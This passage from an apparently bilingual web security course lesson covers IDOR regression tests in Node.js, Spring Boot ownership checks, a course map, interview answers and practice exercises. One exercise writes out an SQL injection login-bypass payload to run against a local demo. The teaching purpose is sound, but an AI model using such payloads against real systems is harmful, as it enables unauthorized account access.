    const res = handleBookingRequest(new Request('http://127.0.0.1:18502/api/bookings/101'));
    assert.equal(res.status, 401);
  });

  it('allows owner to read their own booking (200)', () =&gt; {
    const res = handleBookingRequest(
      new Request('http://127.0.0.1:18502/api/bookings/101', { headers: { 'x-user-id': 'an' } })
    );
    assert.equal(res.status, 200);
  });

  it('blocks another user from reading someone else booking (403)', () =&gt; {
    const res = handleBookingRequest(
      new Request('http://127.0.0.1:18502/api/bookings/102', { headers: { 'x-user-id': 'an' } })
    );
    assert.equal(res.status, 403);
  });
});</code></pre>
<div class="out">▶ Booking API access control
  ✔ blocks anonymous requests with 401 (17.571166ms)
  ✔ allows owner to read their own booking (200) (0.419667ms)
  ✔ blocks another user from reading someone else booking (403) (0.206667ms)
✔ Booking API access control (18.807958ms)
ℹ tests 3
ℹ suites 1
ℹ pass 3
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 92.633583</div>
<p>Three assertions running in under 100 milliseconds. Put that test suite in CI, and if anyone ever drops the ownership check, the pull request turns red before it can merge.</p>

<h4>On the Spring Boot / Java side</h4>
<p>Security principles do not change when you switch from Node.js to Java/Spring Boot — only the syntax does. In Spring Boot, you enforce record ownership in the service or controller against the authenticated <code>Principal</code> (the object representing the logged-in user injected by Spring Security, throwing <code>403 Forbidden</code> when mismatched), and you use named parameters (<code>:username</code>) in Spring Data JPA repositories instead of concatenating query strings (this snippet is illustrative and not executed in this lesson; it enforces the exact same ownership and parameterization rules as the Node.js demos above):</p>
<pre><code class="language-java"><span class="tok-comment">// Spring Boot controller / service ownership check (prevents IDOR)</span>
@GetMapping("/api/bookings/{id}")
public BookingDto getBooking(@PathVariable Long id, Principal principal) {
    Booking booking = bookingRepository.findById(id)
        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));

    if (!booking.getOwnerUsername().equals(principal.getName())) {
        throw new ResponseStatusException(HttpStatus.FORBIDDEN, "FORBIDDEN_NOT_OWNER");
    }
    return BookingDto.from(booking);
}

<span class="tok-comment">// Spring Data JPA parameterized query (prevents SQL/JPQL injection)</span>
@Query("SELECT u FROM User u WHERE u.username = :username")
Optional&lt;User&gt; findByUsername(@Param("username") String username);</code></pre>

<h3>How web security relates to adjacent fields — and what prerequisites you need</h3>
<p>Beginners often confuse five security terms that sound similar in job posts. Here is how they fit together, and which course on this site covers each one:</p>
<table>
  <thead>
    <tr><th>Field</th><th>Core focus</th><th>Relationship to Web Security</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Web Security (this course)</strong></td><td>Preventing and fixing vulnerabilities inside web apps, APIs, browsers, and dependencies</td><td>Your daily developer skillset (OWASP Top 10, code fixes, tests)</td></tr>
    <tr><td><strong>Authentication</strong> (<a href="/courses/authentication">course</a>)</td><td>Login flows, OAuth 2.0 / OIDC, MFA, passkeys, session/JWT architecture</td><td>Deep dive into one pillar; Chapter 4 here focuses on auth attack patterns</td></tr>
    <tr><td><strong>Applied Cryptography</strong> (<a href="/courses/applied-cryptography">course</a>)</td><td>Hashes, HMAC, AES, RSA/Ed25519, TLS internals</td><td>The mathematical building blocks used by HTTPS, JWTs, and password hashing</td></tr>
    <tr><td><strong>Network Security</strong> (<a href="/courses/network-security">course</a>)</td><td>Firewalls, VPNs, VLANs, TLS inspection, Zero Trust networking</td><td>Protects the network perimeter around your servers; does not fix buggy API code</td></tr>
    <tr><td><strong>DevSecOps</strong> (<a href="/courses/devsecops">course</a>)</td><td>Automating security scanners, secret checks, and policy gates in CI/CD</td><td>Runs the checks you learn here automatically on every commit and deploy</td></tr>
    <tr><td><strong>Blue Team &amp; SIEM</strong> (<a href="/courses/blue-team-siem">course</a>)</td><td>Log aggregation, alert rules, threat hunting, digital forensics</td><td>Detects and investigates live attacks across the whole company infrastructure</td></tr>
    <tr><td><strong>Threat Modeling</strong> (<a href="/courses/threat-modeling">course</a>)</td><td>STRIDE, attack trees, designing controls before coding</td><td>Introduced in Lesson 0.2 here; explored deeply in its own course</td></tr>
    <tr><td><strong>Penetration Testing (Pentest)</strong></td><td>Authorized simulated attacks to uncover weaknesses and write reports</td><td>Attack-side specialist role; this course teaches the builder/defender side</td></tr>
  </tbody>
</table>
<p><strong>What prerequisites do you need?</strong> Basic familiarity with HTML/JavaScript/HTTP (<a href="/courses/web-foundations">Web Foundations</a>), writing simple APIs in <a href="/courses/nodejs">Node.js</a>, basic SQL (<a href="/courses/postgresql">PostgreSQL</a>), <a href="/courses/git">Git</a>, and <a href="/courses/docker">Docker</a> (used from Lesson 0.1 to run the safe vulnerable app locally). <strong>Crucial note:</strong> this course is designed to be self-contained from zero — every concept we use is explained right where you need it. Links to other courses are optional deep-dives, never mandatory detours.</p>

<h3>What you can do after this course, career paths — and real organizations using these standards</h3>
<p><strong>What you will be able to do after finishing all 11 chapters:</strong></p>
<ul>
  <li>Read any Node.js, Express, Next.js, or Spring Boot codebase and spot high-risk patterns (injection, XSS, IDOR, mass assignment, unsafe uploads, SSRF, leaked secrets) before they reach production.</li>
  <li>Patch vulnerabilities properly at the root cause and write automated security regression tests in CI so bugs never come back.</li>
  <li>Harden HTTP headers, cookies, CORS, CSP, file uploads, and npm dependencies on a real deployed VPS or cloud app.</li>
  <li>Perform a structured pre-launch security review and write a clear vulnerability report with evidence, severity, and remediation steps (Chapter 11 capstone).</li>
  <li>Answer backend security interview questions clearly with real examples from your own projects.</li>
</ul>
<p><strong>Study path right after this lesson and across every chapter:</strong> after finishing this Lesson 0.8, continue in order through <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">0.9</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">0.1</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">0.2</a> → <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> (where you submit your chosen project topic for Project Milestone 0) → <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>. Every subsequent chapter (Chapters 1–11) finishes with the same three-part wrap-up: a hands-on <strong>Lab + Project Milestone</strong> (<code>x.5</code>) followed by an <strong>8-question chapter Quiz</strong> (<code>x.6</code>).</p>
<p><strong>Career paths this opens:</strong></p>
<div class="kv-grid">
  <div class="kv"><span class="k">Backend / Full-stack Developer (main path)</span><span class="v">The biggest immediate advantage for OJT internships and junior roles. Teams building fintech, e-commerce, or enterprise outsourcing projects strongly prefer developers who do not ship IDOR or injection bugs.</span></div>
  <div class="kv"><span class="k">Application Security (AppSec) Engineer</span><span class="v">Partners with engineering teams on threat models, secure code reviews, <strong>SAST/DAST</strong> tooling (SAST = static source-code scanning; DAST = dynamic testing against a running app), and fixing vulnerability backlogs. Almost all great AppSec engineers start with strong backend experience.</span></div>
  <div class="kv"><span class="k">DevSecOps Engineer</span><span class="v">Embeds secret scanning, dependency auditing, <strong>SBOM</strong> (Software Bill of Materials — a full inventory of software components) generation, and container hardening directly into GitHub Actions and Kubernetes pipelines.</span></div>
  <div class="kv"><span class="k">Security Engineer / Pentester</span><span class="v">Tests applications for flaws under authorized engagements or runs bug-bounty triage; understanding how developers write frameworks makes finding and explaining bugs dramatically sharper.</span></div>
</div>
<p><strong>Real organizations and standards that rely on these practices (official sources):</strong></p>
<ul>
  <li><strong>PCI DSS (Payment Card Industry Data Security Standard — a contractual standard enforced via banks and card brands, not a law):</strong> Requirement 6 (such as v4.0 Requirement 6.2.4) requires organizations handling payment cards to develop secure software and defend against common web attacks such as injection, XSS, and broken access control; teams commonly use the OWASP Top 10 as a practical reference.</li>
  <li><strong>NIST &amp; CISA:</strong> The U.S. National Institute of Standards and Technology publishes the <strong>Secure Software Development Framework (SSDF, SP 800-218)</strong> and maintains the <strong>National Vulnerability Database (NVD)</strong>; CISA's <strong>Secure by Design</strong> initiative urges software makers to eliminate entire vulnerability classes by default rather than pushing the burden onto customers.</li>
  <li><strong>Major technology companies running public AppSec &amp; Bug Bounty programs:</strong> <strong>Google</strong> (Vulnerability Reward Program, launched in 2010), <strong>Microsoft</strong> (MSRC), <strong>GitHub</strong>, and <strong>Shopify</strong> maintain large internal security teams and still pay external researchers for web vulnerabilities (IDOR, XSS, SSRF, auth bypass) because product developers ship new features every day.</li>
  <li><strong>Modern frameworks baking OWASP defenses into defaults:</strong> React escapes JSX text automatically to curb XSS, Spring Security enables CSRF protection and security headers out of the box, and ORMs like Prisma parameterize queries by default.</li>
</ul>

<h3>Course map &amp; how it connects with other courses</h3>
<p>Here is the twelve-part journey from zero to a full break-and-fix capstone:</p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">Section 0 — Mindset, real breaches, safe Docker lab &amp; threat modelling</div><div class="lz-nsub">Mental model, OWASP history, local vulnerable app (OWASP Juice Shop), STRIDE in 20 minutes, Lab 0 + Quiz 0.</div></div></div>
  <div class="lz-node"><span class="lz-badge">1–2</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 1–2 — Injection &amp; Cross-Site Scripting (XSS)</div><div class="lz-nsub">SQL, NoSQL, command injection, path traversal, defense in depth; Stored/Reflected/DOM XSS, React/Next.js traps, DOMPurify, and Content Security Policy (CSP).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3–4</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 3–4 — Broken Access Control &amp; Authentication</div><div class="lz-nsub">IDOR/BOLA, server-side RBAC, mass assignment, automated authz matrices; bcrypt/argon2 passwords, safe cookies, JWT traps, rate limiting, and MFA.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5–6</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 5–6 — Browser defenses, SSRF &amp; File Uploads</div><div class="lz-nsub">CSRF &amp; SameSite, CORS traps, clickjacking, security headers checklist; SSRF to cloud metadata, safe R2/S3 uploads, XXE/prototype pollution, and ReDoS.</div></div></div>
  <div class="lz-node"><span class="lz-badge">7–8</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 7–8 — Secrets &amp; Supply Chain</div><div class="lz-nsub">.env vs secret managers, leaked Git history (gitleaks), Docker/CI secrets, NEXT_PUBLIC_ traps; npm audit, malicious packages, Dependabot, and SBOM.</div></div></div>
  <div class="lz-node"><span class="lz-badge">9–10</span><div class="lz-nbody"><div class="lz-ntitle">Chapters 9–10 — Logging, Incident Response &amp; Security Reviews</div><div class="lz-nsub">Logging without leaking tokens, attack detection, small-team incident response, ransomware-resilient backups; Node+Next.js checklist, ZAP/Semgrep/CodeQL, and interviews.</div></div></div>
  <div class="lz-node"><span class="lz-badge">11</span><div class="lz-nbody"><div class="lz-ntitle">Chapter 11 — Capstone: Break and fix a 10-bug clinic booking app</div><div class="lz-nsub">Find all 10 planted vulnerabilities, patch them at the root, write CI regression tests, and deliver a professional security report.</div></div></div>
</div>
<table>
  <thead>
    <tr><th>Timing</th><th>Recommended courses on this platform</th><th>Why they connect</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Before (optional foundation)</strong></td><td><a href="/courses/web-foundations">Web Foundations</a> · <a href="/courses/nodejs">Node.js</a> · <a href="/courses/postgresql">PostgreSQL</a> · <a href="/courses/git">Git &amp; GitHub</a> · <a href="/courses/docker">Docker</a></td><td>HTTP, Express, SQL, Git history, and running the Docker lab cleanly</td></tr>
    <tr><td><strong>Alongside (pair directly)</strong></td><td><a href="/courses/authentication">Authentication</a> · <a href="/courses/prisma-orm">Prisma ORM</a> · <a href="/courses/nextjs">Next.js</a> · <a href="/courses/spring-boot">Spring Boot</a> · <a href="/courses/testing">Testing</a> · <a href="/courses/object-storage">Object Storage (R2)</a></td><td>Directly matches the real stack you harden across Chapters 1–7</td></tr>
    <tr><td><strong>After (go deeper)</strong></td><td><a href="/courses/threat-modeling">Threat Modeling</a> · <a href="/courses/devsecops">DevSecOps</a> · <a href="/courses/applied-cryptography">Applied Cryptography</a> · <a href="/courses/network-security">Network Security</a> · <a href="/courses/cloud-container-security">Cloud &amp; K8s Security</a> · <a href="/courses/blue-team-siem">Blue Team &amp; SIEM</a> · <a href="/courses/incident-response">Incident Response</a> · <a href="/courses/privacy-data-law">Privacy &amp; Data Law</a></td><td>Specialize in AppSec, DevSecOps, Blue Team, or secure system design</td></tr>
  </tbody>
</table>

<h3>Your course-long project — pick a topic to harden across 11 chapters</h3>
<p>Reading about security builds awareness; hardening one real project week after week builds instinct. At the end of every chapter, the <strong>Lab + Project Milestone</strong> lesson (<a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">0.3</a>, then <code>1.5</code> through <a href="/courses/web-security/learn?lessonSlug=sec-11-5-lab">11.5</a>) asks you to apply that chapter's defenses directly to your chosen project, followed by an <strong>8-question chapter Quiz</strong> (<a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">0.4</a>, then <code>1.6</code> through <a href="/courses/web-security/learn?lessonSlug=sec-11-6-quiz">11.6</a>) — ending with a portfolio-ready hardened codebase and a security report you can defend in interviews.</p>
<p>Pick one of these six suggested topics, or propose your own:</p>
<table>
  <thead>
    <tr><th>#</th><th>Suggested project topic</th><th>Primary security challenges you will solve</th></tr>
  </thead>
  <tbody>
    <tr><td>1</td><td><strong>LabFlow — Campus Lab &amp; Equipment Booking API</strong></td><td>Student/lecturer/admin RBAC, IDOR on bookings, approval state integrity, PDF equipment form uploads</td></tr>
    <tr><td>2</td><td><strong>MiniLMS — Course Store &amp; Homework Submission Portal</strong></td><td>Paid-content access control, Stored XSS in lesson comments, safe ZIP/PDF submissions, secret protection</td></tr>
    <tr><td>3</td><td><strong>CampusWallet — Internal Points &amp; Canteen Payment Sandbox</strong></td><td>Transfer authorization, preventing parameter tampering, webhook signature verification, tamper-evident audit logs</td></tr>
    <tr><td>4</td><td><strong>StudyHub — Student Q&amp;A &amp; Markdown Notes Network</strong></td><td>Sanitizing user Markdown (DOMPurify), strict CSP, privacy controls when blocking users, rate-limiting login</td></tr>
    <tr><td>5</td><td><strong>ClinicDesk — Small Clinic Appointment &amp; Patient Records Portal</strong></td><td>Sensitive medical record ownership checks, zero PII/token leakage in logs, session revocation on password reset</td></tr>
    <tr><td>6</td><td><strong>TeamVault — Group Project File &amp; Link Sharing Hub</strong></td><td>Presigned R2/S3 upload hardening, blocking HTML/SVG execution, SSRF defense on URL imports, expiring share links</td></tr>
    <tr><td>7</td><td><strong>Custom topic (your own choice)</strong></td><td>Bring your own SWP391 project or side product (needs at least 2 user roles, 1 database, and 1 sensitive data flow)</td></tr>
  </tbody>
</table>
<div class="callout ok"><strong>Action now:</strong> decide which of the 6 topics (or your own project) you want to harden throughout the course, and <strong>register your capstone project topic below</strong> — you will formally submit this chosen topic in the Project Milestone section of <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> before taking <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</div>

<h3>How companies do this in practice</h3>
<p>Mature engineering teams do not wait until the night before launch to call a pentester. They practice <strong>Shift Left</strong> — catching security flaws as early as design and pull-request review, where a fix takes ten minutes instead of an emergency incident response:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">1 · Design</span><span class="lz-t">Quick threat check</span><span class="lz-d">Before coding a new endpoint, ask: who is allowed to call it, what untrusted input enters, and what is the worst abuse case?</span></div>
  <div class="lz-step"><span class="lz-k">2 · Code</span><span class="lz-t">Safe defaults</span><span class="lz-d">Use parameterized ORM/SQL queries, server-side ownership checks, and runtime env secrets from line one.</span></div>
  <div class="lz-step"><span class="lz-k">3 · PR Review</span><span class="lz-t">4-question security check</span><span class="lz-d">Reviewers verify: input validated/parameterized? Ownership enforced? No secrets committed? Security test included?</span></div>
  <div class="lz-step"><span class="lz-k">4 · CI Pipeline</span><span class="lz-t">Automated gates</span><span class="lz-d">GitHub Actions runs authz regression tests, secret scanning (gitleaks), dependency audits (npm audit), and SAST (Semgrep/CodeQL).</span></div>
  <div class="lz-step"><span class="lz-k">5 · Production</span><span class="lz-t">Monitor &amp; rotate</span><span class="lz-d">Watch for 401/403 spikes and path scans, keep logs free of secrets, and rehearse key rotation and backup restores.</span></div>
</div>

<h3>What interviewers will ask</h3>
<p>In OJT and junior backend interviews (Node.js or Spring Boot), interviewers rarely ask you to write an exploit from scratch. They check whether you understand the root cause and know how to prevent it cleanly:</p>
<ol>
  <li><strong>"What is the difference between authentication and authorization? Give a concrete example of a bug when one exists without the other."</strong><br><em>Strong concise answer:</em> Authentication verifies <em>who</em> the caller is (e.g., valid session/JWT — missing it returns <code>401 Unauthorized</code>). Authorization verifies <em>what</em> that caller is allowed to access (missing permission returns <code>403 Forbidden</code>). If <code>GET /api/bookings/:id</code> checks login (authentication) but forgets to verify <code>booking.ownerId === req.user.id</code> (authorization), any logged-in user can read other users' bookings by changing the ID — that is IDOR / Broken Access Control, #1 in both OWASP Top 10:2021 and 2025.</li>
  <li><strong>"What is the OWASP Top 10? Name three common backend vulnerabilities and how you prevent them in code."</strong><br><em>Strong concise answer:</em> It is OWASP's community-driven awareness list of the ten most critical web application security risks. Three common backend ones: (1) Broken Access Control — enforce ownership and role checks on the server for every record; (2) Injection — always use parameterized queries / prepared statements (or safe Prisma/JPA parameters) instead of string concatenation; (3) Authentication failures — hash passwords with salted bcrypt/argon2, use HttpOnly/Secure/SameSite cookies, and revoke old sessions on password change.</li>
  <li><strong>"You accidentally pushed a <code>.env</code> file containing a database password or API key to a public GitHub repo. What is your very first step?"</strong><br><em>Strong concise answer:</em> Immediately <strong>revoke and rotate the leaked key/password</strong>. Automated bots scrape public GitHub commits within minutes, so deleting the commit or rewriting Git history alone does <em>not</em> make an exposed secret safe. Only after rotating the secret do you scrub Git history, add <code>.env</code> to <code>.gitignore</code>, and enable secret scanning (such as gitleaks) in CI.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
  <li>Create a local folder (for example <code>web-sec-0</code>), save Demo 1 as <code>01-idor-nhin-len.mjs</code>, and run <code>node 01-idor-nhin-len.mjs</code>. Add a third booking <code>103</code> owned by <code>cuong</code> to the <code>bookings</code> <code>Map</code>, update the loop inside <code>runScenario</code> to <code>for (const id of ['101', '102', '103'])</code>, and re-run to verify that <code>an</code> gets <code>200</code> on booking <code>103</code> before the fix and <code>403 FORBIDDEN_NOT_OWNER</code> after the fix.</li>
  <li>Save Demo 2 as <code>02-sqli-xem-truoc.mjs</code> and run <code>node 02-sqli-xem-truoc.mjs</code>. Change <code>payloadUser</code> to <code>' OR '1'='1' --</code> and run again: confirm that <code>loginUnsafe</code> still leaks an account while <code>loginSafe</code> returns <code>null</code>.</li>
  <li>Save Demo 3 as <code>03-regression-test.mjs</code> and run <code>node --test --test-reporter=spec 03-regression-test.mjs</code>. Temporarily comment out the <code>if (booking.ownerId !== userId)</code> block, re-run the test to see it turn <strong>red</strong> (proving the test truly catches the regression), then restore the check and verify all 3 tests pass.</li>
  <li>Pick your course-long project topic from the table above and write down three bullet points: (a) what user roles exist, (b) what the single most sensitive record or secret is, and (c) what would happen if an unauthorized user read or modified it.</li>
</ol>
<p><strong>Done when:</strong> you have seen <code>403 FORBIDDEN_NOT_OWNER</code> block booking <code>103</code> locally, observed <code>loginSafe</code> return <code>null</code> on two different SQL injection payloads, watched <code>03-regression-test.mjs</code> fail when the check is removed and pass (<code>pass 3, fail 0</code>) when restored, and written your 3-bullet project security note.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Web security</span><span class="v">The practice of protecting web apps, APIs, browsers, and user data from intentional abuse across code, config, and operations.</span></div>
  <div class="kv"><span class="k">OWASP</span><span class="v">Open Worldwide Application Security Project — non-profit community founded in 2001 publishing free application security standards, cheat sheets, and tools.</span></div>
  <div class="kv"><span class="k">OWASP Top 10</span><span class="v">Data-driven awareness list of the ten most critical web application security risks (editions in 2003, 2004, 2007, 2010, 2013, 2017, 2021, and 2025).</span></div>
  <div class="kv"><span class="k">Trust boundary</span><span class="v">The line separating untrusted external input (browser, mobile app, curl, bots) from trusted backend logic and databases.</span></div>
  <div class="kv"><span class="k">Authentication vs Authorization</span><span class="v">Authentication proves who you are (401 if missing); authorization checks what you are allowed to do on a specific resource (403 if denied).</span></div>
  <div class="kv"><span class="k">IDOR / BOLA</span><span class="v">Insecure Direct Object Reference / Broken Object Level Authorization — accessing another user's object by changing its ID when the server skips ownership checks.</span></div>
  <div class="kv"><span class="k">SQL Injection</span><span class="v">Mixing untrusted input directly into SQL command text so an attacker changes the query's meaning; prevented by parameterized queries.</span></div>
  <div class="kv"><span class="k">Security regression test</span><span class="v">An automated test proving a patched vulnerability stays blocked in future commits.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Web security is everyday engineering across five layers — not a firewall setting and not a job you can hand off completely to another team.</li>
  <li>Draw a trust boundary at your API edge: HTTPS, login tokens, and hidden frontend buttons never replace server-side authorization and parameterized queries.</li>
  <li>OWASP (founded 2001) created the OWASP Top 10 (2003–2025) to give developers a shared language for real-world risks; Broken Access Control holds #1 in both 2021 and 2025 (and the 2025 edition folds SSRF into A01 and elevates Software Supply Chain Failures to A03).</li>
  <li>Real breaches like MOVEit Transfer (2023, CVE-2023-34362) and Capital One (2019), as well as real student production bugs, trace back to missing checks in ordinary code.</li>
  <li>Follow the iron ethical rule: only test exploits on your own local system (<code>127.0.0.1</code>), on authorized training platforms/CTFs, or with explicit written authorization.</li>
  <li>Every fix in this course follows the professional loop: see the bug locally → patch the root cause → lock it with an automated regression test.</li>
</ul>

<h3>📚 Complete references &amp; resources</h3>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 — Official Project</span><span class="lc-sub">The canonical risk list, data methodology, CWE mappings, and edition history straight from OWASP.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Cheat Sheet Series</span><span class="lc-sub">Concise, battle-tested implementation guides for SQLi prevention, XSS, authorization, passwords, headers, and secrets.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Project (API Top 10)</span><span class="lc-sub">Focused on REST and JSON API risks, led by Broken Object Level Authorization (BOLA/IDOR).</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy</span><span class="lc-sub">Free, interactive, browser-based security labs covering SQLi, XSS, access control, CSRF, SSRF, and JWTs.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/Security" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Web Security</span><span class="lc-sub">Authoritative browser-side reference for CSP, CORS, cookies, SameSite, and HTTP security headers.</span></span>
</a>
<a class="link-card" href="https://expressjs.com/en/advanced/best-practice-security.html" target="_blank" rel="noopener">
  <span class="lc-ico">⚡</span>
  <span class="lc-body"><span class="lc-title">Express.js — Security Best Practices</span><span class="lc-sub">Official production hardening checklist for Node.js/Express backends: Helmet, cookies, rate limiting, and TLS.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/index.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference Documentation</span><span class="lc-sub">Official Java/Spring Boot security architecture, method-level authorization, CSRF, and header defaults.</span></span>
</a>
<a class="link-card" href="https://nvd.nist.gov/" target="_blank" rel="noopener">
  <span class="lc-ico">🗂️</span>
  <span class="lc-body"><span class="lc-title">NIST National Vulnerability Database (NVD)</span><span class="lc-sub">Search real CVE records (such as CVE-2023-34362) with severity scores and official advisories.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/" target="_blank" rel="noopener">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE — Common Weakness Enumeration</span><span class="lc-sub">The standard catalog of software weakness root causes that underpins OWASP Top 10 categories.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Next lesson · Start here (2/2) — Real breaches, and how to study without getting lost</span><span class="lc-sub">Deep-dive into Equifax 2017, leaked GitHub keys, student traps, and a step-by-step study plan.</span></span>
</a>
<a class="link-card" href="/courses/authentication">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Related course · Authentication</span><span class="lc-sub">Pair with Chapter 4 when you want full architecture for OAuth 2.0, OIDC, sessions, and passkeys.</span></span>
</a>
<a class="link-card" href="/courses/threat-modeling">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">Related course · Threat Modeling &amp; Secure Design</span><span class="lc-sub">Go deeper after Lesson 0.2 into STRIDE, attack trees, and designing secure architectures upfront.</span></span>
</a>
<p class="note-ct"><strong>Next up:</strong> <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Start here (2/2)</a> — famous documented breaches, the mistakes student projects repeat every semester, and how to pace this course without burning out.</p>
</div>

<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bắt đầu tại đây (1/2)</span>
<h2>Bảo mật web không phải phim hacker — đó là kỹ năng viết code hằng ngày của mọi lập trình viên</h2>
<p class="lead">Chào mừng bạn. Có thể bạn đã từng tự tay dựng xong một API Express, một trang Next.js hay một đồ án Spring Boot chạy mượt ở buổi demo. Đăng nhập có rồi, HTTPS có ổ khoá xanh rồi, nút Admin cũng đã ẩn đi với người dùng thường — nhìn qua thấy “chắc là an toàn”. Trong khoảng hai mươi lăm phút tới, bạn sẽ hiểu bảo mật web thật ra là gì qua hình ảnh đời thường, OWASP và Top 10 ra đời từ đâu, tự tay nhìn thấy và vá ngay hai lỗ hổng thật trên máy của mình, nắm chắc ranh giới đạo đức khi học bảo mật, chọn đề tài dự án xuyên suốt khoá, và biết công ty cùng phỏng vấn viên thật sự chờ đợi điều gì ở một lập trình viên.</p>
<p>Bài này và <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a> là cánh cửa vào toàn khoá. Ở đây bạn nắm mô hình tư duy, chạy ba demo thực tế đầu tiên trên máy cục bộ và chọn đề tài dự án xuyên suốt. Bài kế tiếp kể kỹ các vụ lộ lọt lớn có nguồn (như Equifax 2017 và lộ khoá trên GitHub), những sai lầm sinh viên hay mắc và lộ trình học để không lạc hướng. Sau đó, <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> dựng sẵn một ứng dụng cố ý có lỗ hổng trong Docker ngay trên máy bạn, <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bài 0.2</a> dạy bạn nhìn ra rủi ro trong 20 phút trước khi gõ dòng code đầu tiên, <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> khép lại Mục 0 cùng Mốc dự án 0 (nộp đề tài bạn chọn), và <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a> kiểm tra lại bằng 8 câu tình huống.</p>

<h3>Bảo mật web là gì — nhìn bằng hình ảnh đời thường trước</h3>
<p>Hãy tạm quên cảnh áo hoodie đen với màn hình chữ xanh chạy loang loáng trên phim. Hãy hình dung một toà chung cư hiện đại có năm lớp bảo vệ. Có cổng bảo vệ chắc chắn ở tầng trệt KHÔNG ngăn được một cư dân mở cửa căn hộ hàng xóm nếu cửa đó quên khoá; và khoá cửa từng phòng cẩn thận cũng vô ích nếu ai đó dán chìa khoá dự phòng ngay dưới tấm thảm chùi chân.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-8-bat-dau-tai-day-a1.webp" alt="Minh hoạ toà nhà năm lớp bảo vệ: cổng quẹt thẻ ở sảnh, khoá từng phòng riêng, bàn kiểm tra phong bì đầu vào, két sắt khoá bí mật và camera giám sát."></p>
<p>Mỗi khu vực trong toà nhà đó ánh xạ thẳng sang một lớp bảo mật web bạn viết trong code: <strong>cổng quẹt thẻ ở sảnh</strong> kiểm xem bạn là ai (<em>authentication — xác thực</em>), <strong>ổ khoá riêng từng căn hộ</strong> kiểm xem bạn có đúng chủ phòng đó không (<em>authorization — phân quyền</em>), <strong>bàn lễ tân soi kỹ từng phong bì gửi vào</strong> ngăn không cho tờ lệnh giả trà trộn vào hồ sơ (<em>input validation &amp; safe parsing — kiểm tra đầu vào và phân tích an toàn</em>), <strong>két sắt thép dày</strong> giữ mật khẩu và khoá API ở dạng không đọc thẳng được kể cả khi có người nhìn trộm (<em>hashing &amp; secret management — băm mật khẩu và quản lý bí mật</em>), và <strong>camera cùng chuông báo động</strong> báo cho bạn biết khi có ai đang thử cạy khoá lúc 3 giờ sáng (<em>logging &amp; monitoring — ghi nhật ký và giám sát</em>).</p>
<div class="kv-grid">
  <div class="kv"><span class="k">Phân quyền hỏng (IDOR — truy cập trực tiếp đối tượng không an toàn)</span><span class="v">Lễ tân khách sạn kiểm tra đúng là bạn đang thuê phòng tại khách sạn (đã đăng nhập), nhưng đưa bạn chìa khoá phòng 405 chỉ vì bạn nói “cho tôi xem phòng 405” — mà không kiểm xem phòng 405 có đúng tên bạn đăng ký không.</span></div>
